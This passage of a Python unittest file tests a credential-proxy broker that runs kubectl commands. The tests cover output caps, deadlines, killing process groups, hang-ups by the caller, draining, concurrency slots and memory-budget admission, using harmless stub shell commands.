        # Bytes that are not UTF-8 decode to a wider text, which `_bounded_text`
        # cuts again; the count is of the text the caller receives, not of the
        # bytes captured, so it never exceeds the cap.
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=4096),
            body="head -c 100000 /dev/zero | LC_ALL=C tr '\\0' '\\377'",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.truncated)
        self.assertLessEqual(result.stdout_bytes, 4096)
        self.assertEqual(len(result.stdout.encode("utf-8")), result.stdout_bytes)
        self.assertEqual(4096, result.output_limit)

    def test_each_stream_is_capped_on_its_own(self):
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=4096),
            body="printf ok; head -c 100000 /dev/zero | tr '\\0' e >&2",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertEqual("ok", result.stdout)
        self.assertEqual("e" * 4096, result.stderr)
        self.assertTrue(result.truncated)

    def test_output_within_the_cap_is_complete_and_not_marked_truncated(self):
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=1 << 20),
            body="head -c 200000 /dev/zero | tr '\\0' b; printf err >&2; exit 3",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertEqual(3, result.exit_code)
        self.assertFalse(result.truncated)
        self.assertEqual(200000, len(result.stdout))
        self.assertEqual("err", result.stderr)
        self.assertEqual((200000, 1 << 20), (result.stdout_bytes, result.output_limit))

    def test_output_that_is_not_utf8_is_bounded_once_decoded(self):
        # Every byte that is not UTF-8 decodes to a three-byte replacement
        # character, so a stream of them at the cap would leave the process,
        # and then the response, three times the cap. The bound is on the
        # decoded text's UTF-8 size, not only on the bytes captured.
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=64 << 10),
            # LC_ALL=C: in a UTF-8 locale the tr of macOS writes \377 as the two bytes of
            # U+00FF, which is valid UTF-8.
            body="head -c 200000 /dev/zero | LC_ALL=C tr '\\0' '\\377'",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.truncated)
        self.assertLessEqual(len(result.stdout.encode("utf-8")), 64 << 10)
        self.assertEqual({"�"}, set(result.stdout))

    def test_valid_utf8_output_is_returned_as_written(self):
        executor = self.fake_kubectl(self.executor(), body="printf 'h\\303\\251llo'")

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertFalse(result.truncated)
        self.assertEqual("héllo", result.stdout)

    def test_a_large_stdin_is_delivered_in_full(self):
        # Larger than a pipe buffer, so the write has to interleave with the
        # reads: a command that echoes its input back would otherwise deadlock
        # against a writer that waits for it to be read.
        executor = self.fake_kubectl(self.executor(max_output_bytes=1 << 24), body="cat")
        payload = "x" * (1 << 20)

        result = executor.execute(["kubectl", "get", "pods"], stdin=payload)

        self.assertEqual(0, result.exit_code)
        self.assertEqual(payload, result.stdout)

    def test_stdin_is_fed_after_the_outputs_close(self):
        # A child that closes stdout and stderr first and then reads its input
        # is still owed the input: the read loop has to keep going for stdin
        # alone, or the child blocks on a half-written pipe until the deadline.
        # `wc` reads all of stdin and reports the count into a file, since its
        # stdout is gone.
        count_file = Path(self.temp_dir.name) / "count"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=2),
            body=f'exec >&- 2>&-; wc -c > "{count_file}"',
        )
        payload = "y" * (1 << 20)

        result = executor.execute(["kubectl", "get", "pods"], stdin=payload)

        self.assertFalse(result.timed_out)
        self.assertEqual(0, result.exit_code)
        self.assertEqual(str(len(payload)), count_file.read_text().strip())

    def test_a_timed_out_command_still_returns_what_it_wrote(self):
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="printf partial; sleep 10",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertEqual(124, result.exit_code)
        self.assertEqual("partial", result.stdout)
        self.assertIn("kubectl command timed out after 1s", result.stderr)

    def test_output_past_the_cap_never_lands_in_this_process(self):
        # The claim the streaming read exists for, checked against the process
        # rather than against the result: 16 MiB printed against a 64 KiB cap
        # must not cost 16 MiB here. Reading the whole output first and
        # truncating afterwards passes every other test in this group and
        # fails this one.
        import tracemalloc

        printed = 16 << 20
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=64 << 10),
            body=f"head -c {printed} /dev/zero | tr '\\0' a",
        )
        tracemalloc.start()
        try:
            tracemalloc.reset_peak()
            result = executor.execute(["kubectl", "get", "pods"])
            _, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()

        self.assertTrue(result.truncated)
        self.assertLess(
            peak, printed // 4, f"{peak} bytes peaked in this process for {printed} printed"
        )

    def test_an_ended_command_gets_sigterm_before_sigkill(self):
        # git removes its lock files on SIGTERM and cannot on SIGKILL, so the
        # end a command gets -- at its deadline or when its caller leaves -- is
        # TERM, a grace period, then KILL. The stub proves the order by writing
        # a marker from its TERM handler.
        marker = Path(self.temp_dir.name) / "terminated"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body=f"trap 'touch \"{marker}\"; exit 143' TERM; sleep 10 & wait $!",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertTrue(
            marker.exists(), "the command was not given SIGTERM before it was killed"
        )

    def test_a_command_that_ignores_sigterm_is_killed_after_the_grace(self):
        # `trap '' TERM` is inherited by the sleep, so nothing in the group
        # exits on the first signal; the second one is what ends it, after the
        # grace and well before the sleep would have.
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="trap '' TERM; sleep 10 & wait $!",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        grace_ms = credential_proxy.KILL_GRACE_SECONDS * 1000
        self.assertGreaterEqual(result.duration_ms, 1000 + grace_ms - 100)
        # The ceiling says the second signal ended the command, not the sleep
        # running out, so it needs seconds of slack rather than a fraction of
        # one: the span includes forking the stub, which a loaded runner can
        # take half a second over, and under a PID 1 that does not reap (the
        # test process itself as PID 1 of a container, say) the killed sleep
        # stays a zombie in the group and the wait after SIGKILL runs its
        # whole bound. How quickly that wait returns once the group is gone
        # is not a matter of wall-clock here; the fake-clock test below pins
        # it.
        self.assertLess(result.duration_ms, 9000)

    def test_a_descendant_that_ignores_sigterm_is_killed_with_the_group(self):
        # The leader (bash) dies on SIGTERM; the shell it started ignores it,
        # and so does that shell's sleep. The second signal has to reach the
        # group whether or not the leader is still there, or the survivors
        # keep the pipes and run on outside the slot they were counted under.
        # The liveness read is immediate: the kill returns only once the group
        # is empty, after SIGKILL as after SIGTERM. This read alone does not
        # pin that wait -- the survivors hold the stub's pipes, so the drain
        # after the kill cannot return until they have exited either way --
        # and test_the_wait_after_sigkill_is_bounded is what does.
        pid_file = Path(self.temp_dir.name) / "stubborn.pid"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body=f'sh -c \'trap "" TERM; echo $$ > "{pid_file}"; sleep 30\' & wait',
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertFalse(
            self.process_is_live(int(pid_file.read_text().strip())),
            "a descendant that ignored SIGTERM outlived the command",
        )

    def test_the_wait_after_sigkill_is_bounded(self):
        # After SIGKILL the kill waits for the group to empty, so that what a
        # command started is gone -- not merely signalled -- when `execute`
        # returns. A group that never reads as empty (a member in
        # uninterruptible sleep, an orphan its reaper has not collected) has
        # to run that wait out rather than hold the slot: every signal-0 probe
        # here answers that the group is still occupied, and the kill still
        # returns once the grace and then the bound run out, the second signal
        # sent once. The clock is faked and the probes counted, so the bound
        # is pinned to its value; and a wait that stopped honouring it fails
        # here at the clock's ceiling, not at the CI job's.
        clock = _FakeClock(
            ceiling=credential_proxy.KILL_GRACE_SECONDS
            + 2 * credential_proxy.KILL_SETTLE_SECONDS
        )
        sent = []
        probes_after_kill = []

        def always_occupied(pgid, signum):
            if signum != 0:
                sent.append((signum, clock.now))
                return None
            if sent and sent[-1][0] == credential_proxy.signal.SIGKILL:
                probes_after_kill.append(clock.now)
            return None

        process = mock.Mock(spec=subprocess.Popen)
        process.pid = 4242
        process.returncode = None
        process.poll.return_value = None
        with (
            mock.patch.object(credential_proxy, "time", clock),
            mock.patch("credential_proxy.os.killpg", always_occupied),
            self.assertLogs("credential-proxy", level="WARNING") as logs,
        ):
            credential_proxy._kill_process_group(process)

        self.assertEqual(
            [credential_proxy.signal.SIGTERM, credential_proxy.signal.SIGKILL],
            [signum for signum, _ in sent],
        )
        killed_at = sent[-1][1]
        self.assertGreaterEqual(killed_at, credential_proxy.KILL_GRACE_SECONDS)
        # One probe per poll across the bound, plus the one at the deadline
        # that finds the group still there and gives up.
        self.assertEqual(
            round(credential_proxy.KILL_SETTLE_SECONDS / credential_proxy.KILL_POLL_SECONDS)
            + 1,
            len(probes_after_kill),
        )
        self.assertAlmostEqual(
            credential_proxy.KILL_SETTLE_SECONDS, clock.now - killed_at, places=6
        )
        # A bound that ran out is the one case an operator may later ask
        # about, so it leaves a line.
        self.assertTrue(
            any("still occupied" in line and "after SIGKILL" in line for line in logs.output),
            logs.output,
        )

    def test_the_wait_after_sigkill_returns_once_the_group_is_gone(self):
        # The other half of the bound: the wait ends when the group empties,
        # one poll later at most, not when KILL_SETTLE_SECONDS runs out. A
        # wall-clock ceiling cannot pin that -- the span includes a fork and,
        # under a PID 1 that does not reap, a zombie that holds the group for
        # the whole bound -- so the clock is faked and the probes counted.
        # The group here ignores SIGTERM, and after SIGKILL it reads occupied
        # once (the members not yet scheduled to exit) and then empty.
        clock = _FakeClock(
            ceiling=credential_proxy.KILL_GRACE_SECONDS
            + 2 * credential_proxy.KILL_SETTLE_SECONDS
        )
        sent = []
        probes_after_kill = []

        def group_that_empties_after_sigkill(pgid, signum):
            if signum != 0:
                sent.append((signum, clock.now))
                return None
            if sent and sent[-1][0] == credential_proxy.signal.SIGKILL:
                probes_after_kill.append(clock.now)
                if len(probes_after_kill) > 1:
                    raise ProcessLookupError
            return None

        process = mock.Mock(spec=subprocess.Popen)
        process.pid = 4242
        process.returncode = None
        process.poll.return_value = None
        with (
            mock.patch.object(credential_proxy, "time", clock),
            mock.patch("credential_proxy.os.killpg", group_that_empties_after_sigkill),
            self.assertNoLogs("credential-proxy", level="WARNING"),
        ):
            credential_proxy._kill_process_group(process)

        self.assertEqual(
            [credential_proxy.signal.SIGTERM, credential_proxy.signal.SIGKILL],
            [signum for signum, _ in sent],
        )
        killed_at = sent[-1][1]
        self.assertGreaterEqual(killed_at, credential_proxy.KILL_GRACE_SECONDS)
        # Two probes: the one that found the group still there and the one
        # that found it gone. A wait that ran to its bound would have made
        # KILL_SETTLE_SECONDS / KILL_POLL_SECONDS of them.
        self.assertEqual(2, len(probes_after_kill))
        self.assertAlmostEqual(
            credential_proxy.KILL_POLL_SECONDS, clock.now - killed_at, places=6
        )

    def test_a_stop_check_that_answers_true_ends_the_command(self):
        # The snapshot clone's watch: asked while the command runs, and a true
        # answer kills it as a hang-up does, long before the deadline.
        for body in ("sleep 30", "exec >&- 2>&-; sleep 30"):
            with self.subTest(body=body):
                process = subprocess.Popen(
                    ["sh", "-c", body], stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE, start_new_session=True,
                )
                asked = []

                def stop():
                    asked.append(time.monotonic())
                    return len(asked) >= 2

                started = time.monotonic()
                credential_proxy._capture_output(process, None, 1 << 16, 30, stop=stop)
                self.assertIsNotNone(process.returncode)
                self.assertLess(time.monotonic() - started, 10)
                self.assertGreaterEqual(len(asked), 2)

    def test_a_child_that_exits_just_after_closing_its_pipes_is_reaped_at_once(self):
        # #5540: a child closes its pipes a moment before it can be reaped.
        # This one closes both, then exits 50 ms later, so the first look
        # always misses; one look then a PIPES_CLOSED_POLL_SECONDS sleep cost
        # half a second here, the short reap poll costs about the 50 ms.
        process = subprocess.Popen(
            ["sh", "-c", "exec >&- 2>&-; sleep 0.05"], stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, start_new_session=True,
        )
        started = time.monotonic()
        captured = credential_proxy._capture_output(process, None, 1 << 16, 30)
        elapsed = time.monotonic() - started
        self.assertEqual(0, process.returncode)
        self.assertFalse(captured.timed_out)
        self.assertLess(elapsed, credential_proxy.PIPES_CLOSED_POLL_SECONDS / 2)

    def test_a_hang_up_after_the_pipes_close_still_ends_the_command(self):
        # With both pipes closed the read loop has nothing to watch, so the
        # wait that follows has to look at the caller itself, or a hang-up in
        # that window leaves the command running to the deadline for nobody.
        pid_file = Path(self.temp_dir.name) / "detached.pid"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30),
            body=f'exec >&- 2>&-; sleep 30 & echo $! > "{pid_file}"; wait',
        )
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.7)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        started = time.monotonic()
        result = executor.execute(
            ["kubectl", "wait", "--for=condition=Ready", "pod/api"], caller=ours
        )

        self.assertTrue(result.abandoned)
        self.assertFalse(result.timed_out)
        self.assertLess(time.monotonic() - started, 10)
        # Immediate, like the other liveness reads: the sleep exits on SIGTERM,
        # and the kill returns from its grace only once the group is empty.
        self.assertFalse(
            self.process_is_live(int(pid_file.read_text().strip())),
            "the sleep the command started outlived the hang-up",
        )

    def test_a_command_that_closes_its_pipes_and_runs_on_still_meets_the_deadline(self):
        # With both pipes closed there is nothing left to read, so the
        # deadline is enforced by the wait that follows -- at the deadline,
        # not at the end of the drain grace a killed command gets. The sleep
        # replaces the shell rather than running under it so that the group
        # holds one process, the child, which exits on SIGTERM and is reaped
        # here: a sleep forked by the shell is reparented at the kill, and
        # under a PID 1 that does not reap (the test process itself as PID 1
        # of a container, say) it stays a zombie in the group, the kill runs
        # the whole grace and then the whole wait after SIGKILL, and the span
        # lands on the ceiling. The ceiling stays where the drain grace is
        # what it has to tell the deadline apart from.
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="exec >&- 2>&-; exec sleep 10",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertEqual(124, result.exit_code)
        self.assertLess(result.duration_ms, 4000)

    # ---- The caller's connection ---------------------------------------------

    @staticmethod
    def process_is_live(pid):
        """Is `pid` still running? A zombie or a missing entry both mean no.

        Read right after `execute()` returns, with no retry: `_kill_process_group`
        returns only once the group is empty, after SIGTERM and after SIGKILL
        alike, or once its bound for that has run out. The reads check that the
        kill reached what the command started; the wait itself is pinned by
        `test_the_wait_after_sigkill_is_bounded`.
        """
        try:
            with open(f"/proc/{pid}/status", encoding="utf-8") as handle:
                for line in handle:
                    if line.startswith("State:"):
                        return line.split()[1] not in {"Z", "X"}
        except OSError:
            return False
        return False

    def test_an_abandoned_caller_ends_the_command_and_everything_it_started(self):
        # A triage session torn down mid-command used to leave its kubectl
        # running to the deadline, holding a slot and buffering output for
        # nobody. `wait` is a long-running verb, so the deadline here is the
        # broker-wide 30s; the result has to come back well before that.
        pid_file = Path(self.temp_dir.name) / "sleeper.pid"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30),
            body=f'sleep 30 & echo $! > "{pid_file}"; wait',
        )
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.5)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        started = time.monotonic()
        result = executor.execute(
            ["kubectl", "wait", "--for=condition=Ready", "pod/api"], caller=ours
        )

        self.assertTrue(result.abandoned)
        self.assertFalse(result.timed_out)
        self.assertLess(time.monotonic() - started, 10)
        # Immediate, like the other liveness reads: the sleep exits on SIGTERM,
        # and the kill returns from its grace only once the group is empty.
        self.assertFalse(
            self.process_is_live(int(pid_file.read_text().strip())),
            "the sleep the command started outlived the command",
        )

    def test_the_drain_ends_a_running_command_and_still_answers_it(self):
        # The broker is stopping, not the caller: the caller stays connected and
        # gets an exit code and a line saying why, where a hang-up gets nothing.
        pid_file = Path(self.temp_dir.name) / "drained.pid"
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30),
            body=f'sleep 30 & echo $! > "{pid_file}"; wait',
        )
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        self.addCleanup(theirs.close)

        def end_commands():
            time.sleep(0.5)
            executor.end_commands.set()

        threading.Thread(target=end_commands, daemon=True).start()
        started = time.monotonic()
        result = executor.execute(["kubectl", "wait", "--for=condition=Ready", "pod/api"], caller=ours)

        self.assertFalse(result.abandoned)
        self.assertFalse(result.timed_out)
        self.assertEqual(credential_proxy.DRAINED_COMMAND_EXIT_CODE, result.exit_code)
        self.assertTrue(result.stderr.endswith(credential_proxy.DRAINED_COMMAND_NOTE))
        self.assertLess(time.monotonic() - started, 10)
        self.assertFalse(
            self.process_is_live(int(pid_file.read_text().strip())),
            "the sleep the command started outlived the drain",
        )

    def test_a_callers_own_stop_is_not_taken_for_the_drain(self):
        # The snapshot clone's ceiling stops its git through the same check; with
        # no drain under way that is the caller's abandonment, not a drained answer.
        executor = self.executor(timeout_seconds=30)
        started = time.monotonic()
        result = executor._execute(["/bin/sh", "-c", "sleep 30"], stop=lambda: True)
        self.assertTrue(result.abandoned)
        self.assertNotEqual(credential_proxy.DRAINED_COMMAND_EXIT_CODE, result.exit_code)
        self.assertNotIn(credential_proxy.DRAINED_COMMAND_NOTE, result.stderr)
        self.assertLess(time.monotonic() - started, 10)

    def test_no_command_starts_after_the_drain_ended_the_commands(self):
        executor = self.fake_kubectl(self.executor(), body="echo ran")
        executor.end_commands.set()
        with mock.patch.object(credential_proxy.subprocess, "Popen") as popen:
            result = executor.execute(["kubectl", "get", "pods"])
        popen.assert_not_called()
        self.assertEqual(credential_proxy.DRAINED_COMMAND_EXIT_CODE, result.exit_code)
        self.assertFalse(result.abandoned)
        # Its own line: nothing ran, so the caller can resend it.
        self.assertEqual(credential_proxy.DRAINED_NOT_STARTED_NOTE, result.stderr)
        self.assertNotIn(credential_proxy.DRAINED_COMMAND_NOTE.strip(), result.stderr)

    def test_a_hang_up_during_no_drain_is_still_abandoned(self):
        # end_commands is what tells the two apart: without it, a killed command
        # whose caller left stays abandoned, with no answer.
        executor = self.fake_kubectl(self.executor(timeout_seconds=30), body="sleep 30")
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.5)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        result = executor.execute(["kubectl", "wait", "--for=condition=Ready", "pod/api"], caller=ours)

        self.assertTrue(result.abandoned)
        self.assertNotIn(credential_proxy.DRAINED_COMMAND_NOTE, result.stderr)

    def test_a_caller_that_stays_connected_does_not_end_the_command(self):
        executor = self.fake_kubectl(self.executor(), body="sleep 0.5; echo done")
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        self.addCleanup(theirs.close)

        result = executor.execute(["kubectl", "get", "pods"], caller=ours)

        self.assertFalse(result.abandoned)
        self.assertEqual(0, result.exit_code)
        self.assertEqual("done\n", result.stdout)

    # Never on Linux, where the broker runs: there the test must run.
    @unittest.skipIf(
        sys.platform != "linux" and _a_half_closed_peer_reports_a_hang_up(),
        _NEEDS_NO_HANG_UP_FOR_A_HALF_CLOSED_PEER,
    )
    def test_a_half_closed_caller_is_not_taken_for_a_hang_up(self):
        # A peer that shut its writing half after the request is still there,
        # waiting for the response; it reads as EOF, and EOF alone must not
        # end its command. On Linux only a peer that closed for good reports POLLHUP.
        executor = self.fake_kubectl(self.executor(), body="sleep 0.5; echo done")
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        self.addCleanup(theirs.close)
        theirs.shutdown(socket.SHUT_WR)

        result = executor.execute(["kubectl", "get", "pods"], caller=ours)

        self.assertFalse(result.abandoned)
        self.assertEqual(0, result.exit_code)
        self.assertEqual("done\n", result.stdout)

    def test_a_caller_that_hangs_up_while_queued_is_dropped_before_anything_starts(self):
        # With every slot busy, a caller that leaves during the wait must not
        # take the slot a live request is waiting for only to fork and kill.
        executor = self.executor(max_concurrent_commands=1)
        self.hold_a_slot(executor, seconds=3)
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.3)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        started = time.monotonic()
        with self.assertRaises(credential_proxy.CallerHungUp) as raised:
            with executor.request_slot(caller=ours):
                self.fail("a slot was granted to a caller that had gone")

        # Back before the slot would have freed.
        self.assertLess(time.monotonic() - started, 2.5)
        self.assertEqual("the caller disconnected while queued for a slot", str(raised.exception))

    def test_a_slot_less_reserver_that_hangs_up_is_named_as_queued_for_the_budget(self):
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=2)
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.3)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        with self.assertRaises(credential_proxy.CallerHungUp) as raised:
            with executor.reserve_child_memory(caller=ours):
                self.fail("a reservation was granted to a caller that had gone")
        self.assertEqual(
            "the caller disconnected while queued for the memory budget", str(raised.exception)
        )

    def test_unexpected_bytes_from_the_caller_are_not_taken_for_a_hang_up(self):
        # After the request body nothing more is expected, but a peer that
        # sends something is still there: the command runs on, unwatched.
        executor = self.fake_kubectl(self.executor(), body="sleep 0.5; echo done")
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        self.addCleanup(theirs.close)
        theirs.sendall(b"not part of this protocol")

        result = executor.execute(["kubectl", "get", "pods"], caller=ours)

        self.assertFalse(result.abandoned)
        self.assertEqual("done\n", result.stdout)

    def test_the_deadline_still_applies_while_a_caller_is_watched(self):
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1), body="sleep 10"
        )
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)
        self.addCleanup(theirs.close)

        result = executor.execute(["kubectl", "get", "pods"], caller=ours)

        self.assertTrue(result.timed_out)
        self.assertFalse(result.abandoned)
        self.assertEqual(124, result.exit_code)

    def test_a_closed_caller_socket_runs_the_command_unwatched(self):
        # Registering a dead descriptor must not fail the command; internal
        # callers pass nothing and this is the same path.
        executor = self.fake_kubectl(self.executor(), body="echo done")
        ours, theirs = socket.socketpair()
        theirs.close()
        ours.close()

        result = executor.execute(["kubectl", "get", "pods"], caller=ours)

        self.assertEqual(0, result.exit_code)
        self.assertEqual("done\n", result.stdout)

    # ---- How many commands run at once ---------------------------------------

    def test_the_concurrency_cap_is_read_from_the_environment(self):
        # Through the argument parser, like the other bounds, so the operator's
        # env entry reaches the executor the way the output cap does.
        with mock.patch.dict(
            os.environ, {credential_proxy.ENV_MAX_CONCURRENT_COMMANDS: "3"}
        ), mock.patch.object(sys, "argv", ["credential_proxy.py"]):
            self.assertEqual(3, credential_proxy.parse_args().max_concurrent_commands)
        with mock.patch.dict(os.environ, {}, clear=False), mock.patch.object(
            sys, "argv", ["credential_proxy.py"]
        ):
            os.environ.pop(credential_proxy.ENV_MAX_CONCURRENT_COMMANDS, None)
            self.assertEqual(
                credential_proxy.DEFAULT_MAX_CONCURRENT_COMMANDS,
                credential_proxy.parse_args().max_concurrent_commands,
            )
        with self.assertRaises(ValueError):
            self.executor(max_concurrent_commands=0)

    def test_an_executor_without_a_limit_has_no_budget(self):
        # Whatever cgroup the test runner is in: only `serve` derives the limit.
        executor = self.executor()
        self.assertIsNone(executor.memory_limit_bytes)
        self.assertIsNone(executor.children_budget_bytes)
        self.assertIsNone(executor.requests_the_budget_admits())

    def test_the_budget_is_the_limit_less_the_resident_reserve(self):
        mib = credential_proxy.MEBIBYTE
        with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
            executor = self.executor(memory_limit_bytes=1024 * mib, max_output_bytes=8 * mib)
        self.assertEqual(1024 * mib, executor.memory_limit_bytes)
        self.assertEqual((1024 - 192) * mib, executor.children_budget_bytes)
        # 832 MiB against 128 MiB reserve + 6 x 8 MiB output per request = 176 MiB.
        self.assertEqual(4, executor.requests_the_budget_admits())
        self.assertTrue(
            any("child memory budget enabled" in line and "admits 4" in line for line in logs.output),
            logs.output,
        )

    def _admission_report(self, executor):
        handler = types.SimpleNamespace(executor=executor, session_slots=credential_proxy.SessionSlots(2))
        return CredentialProxyHandler._admission_report(handler)

    def test_the_admission_report_at_the_default_limit_is_the_slot_cap(self):
        mib = credential_proxy.MEBIBYTE
        with self.assertLogs(credential_proxy.LOGGER, level="INFO"):
            executor = self.executor(memory_limit_bytes=2048 * mib, max_output_bytes=8 * mib)
        # 1,856 MiB over 176 MiB a request fits 10; the slot cap of 8 binds.
        self.assertEqual(
            {"slot_cap": 8, "budget_admits": 10, "admitted": 8, "interactive_cap": 7, "session_cap": 2},
            self._admission_report(executor),
        )

    def test_the_admission_report_at_a_1gi_limit_is_the_budget(self):
        mib = credential_proxy.MEBIBYTE
        with self.assertLogs(credential_proxy.LOGGER, level="INFO"):
            executor = self.executor(memory_limit_bytes=1024 * mib, max_output_bytes=8 * mib)
        # GKE Autopilot without bursting, with a CR that sets a 1Gi request: the limit is the request, and 832 MiB fits 4.
        self.assertEqual(
            {"slot_cap": 8, "budget_admits": 4, "admitted": 4, "interactive_cap": 3, "session_cap": 2},
            self._admission_report(executor),
        )

    def test_the_admission_report_without_a_budget_is_the_slot_cap(self):
        executor = self.executor()
        self.assertEqual(
            {"slot_cap": 8, "budget_admits": None, "admitted": 8, "interactive_cap": 7, "session_cap": 2},
            self._admission_report(executor),
        )

    def _report_with_replicas_file(self, content, executor=None):
        """The admission report with the replicas file at a temporary path
        holding ``content``; None writes no file."""
        executor = executor or self.executor()
        directory = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, directory)
        path = os.path.join(directory, "replicas")
        if content is not None:
            Path(path).write_text(content, encoding="utf-8")
        with mock.patch.dict(os.environ, {credential_proxy.EXEC_REPLICAS_FILE_ENV: path}):
            return self._admission_report(executor)

    def test_a_replica_count_adds_the_tiers_totals(self):
        self.assertEqual(
            {
                "slot_cap": 8, "budget_admits": None, "admitted": 8, "interactive_cap": 7, "session_cap": 2,
                "replicas": 2, "tier_admitted": 16, "tier_interactive_cap": 14,
            },
            self._report_with_replicas_file(" 2\n"),
        )

    def test_the_tiers_totals_are_the_admitted_count_below_the_slot_cap(self):
        mib = credential_proxy.MEBIBYTE
        with self.assertLogs(credential_proxy.LOGGER, level="INFO"):
            executor = self.executor(memory_limit_bytes=1024 * mib, max_output_bytes=8 * mib)
        # The 1Gi budget admits 4 of the 8 slots, so each total is the admitted count's, not the slot cap's.
        self.assertEqual(
            {
                "slot_cap": 8, "budget_admits": 4, "admitted": 4, "interactive_cap": 3, "session_cap": 2,
                "replicas": 2, "tier_admitted": 8, "tier_interactive_cap": 6,
            },
            self._report_with_replicas_file("2", executor),
        )

    def test_a_replica_count_above_the_crs_bound_is_held_to_it(self):
        report = self._report_with_replicas_file("40")
        self.assertEqual(credential_proxy.EXEC_REPLICAS_MAX, report["replicas"])
        self.assertEqual(8 * credential_proxy.EXEC_REPLICAS_MAX, report["tier_admitted"])
        self.assertEqual(7 * credential_proxy.EXEC_REPLICAS_MAX, report["tier_interactive_cap"])

    def test_no_usable_replica_count_adds_no_tier_keys(self):
        per_replica = {"slot_cap": 8, "budget_admits": None, "admitted": 8, "interactive_cap": 7, "session_cap": 2}
        executor = self.executor()
        for name, content in {
            "missing": None, "empty": "", "blank": " \n", "text": "abc", "zero": "0", "negative": "-1",
            "a sign": "+2", "an underscore": "1_0", "a fraction": "2.5",
        }.items():
            with self.subTest(case=name), self.assertNoLogs(credential_proxy.LOGGER, level="INFO"):
                self.assertEqual(per_replica, self._report_with_replicas_file(content, executor))

    def test_an_unreadable_replicas_file_adds_no_tier_keys(self):
        directory = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, directory)
        not_utf8 = os.path.join(directory, "not-utf8")
        Path(not_utf8).write_bytes(b"\xff2")
        executor = self.executor()
        for name, path in {"a directory": directory, "not UTF-8": not_utf8}.items():
            with self.subTest(case=name), mock.patch.dict(os.environ, {credential_proxy.EXEC_REPLICAS_FILE_ENV: path}), \
                    self.assertNoLogs(credential_proxy.LOGGER, level="INFO"):
                self.assertNotIn("replicas", self._admission_report(executor))

    def test_the_replicas_file_is_the_default_path_unless_the_variable_names_another(self):
        directory = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, directory)
        default, named = os.path.join(directory, "default"), os.path.join(directory, "named")
        Path(default).write_text("2", encoding="utf-8")
        Path(named).write_text("3", encoding="utf-8")
        executor = self.executor()
        environ = {k: v for k, v in os.environ.items() if k != credential_proxy.EXEC_REPLICAS_FILE_ENV}
        with mock.patch.object(credential_proxy, "EXEC_REPLICAS_FILE", default):
            with mock.patch.dict(os.environ, environ, clear=True):
                self.assertEqual(2, self._admission_report(executor)["replicas"])
            with mock.patch.dict(os.environ, {credential_proxy.EXEC_REPLICAS_FILE_ENV: named}):
                self.assertEqual(3, self._admission_report(executor)["replicas"])
        self.assertEqual("/etc/credential-proxy-exec-tier/replicas", credential_proxy_client.EXEC_REPLICAS_FILE)

    def test_a_missing_limit_is_logged_once_at_startup(self):
        with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
            self.executor(memory_limit_bytes=None)
        self.assertTrue(any("child memory budget disabled" in line for line in logs.output), logs.output)

    def test_a_limit_under_the_floor_disables_the_budget_with_a_warning(self):
        # Autopilot without bursting sets limits equal to requests, so the
        # proxy's limit there is its memory request; at 512Mi, under the
        # floor, a budget derived from it would admit one request at a time,
        # worse than slot-only admission.
        mib = credential_proxy.MEBIBYTE
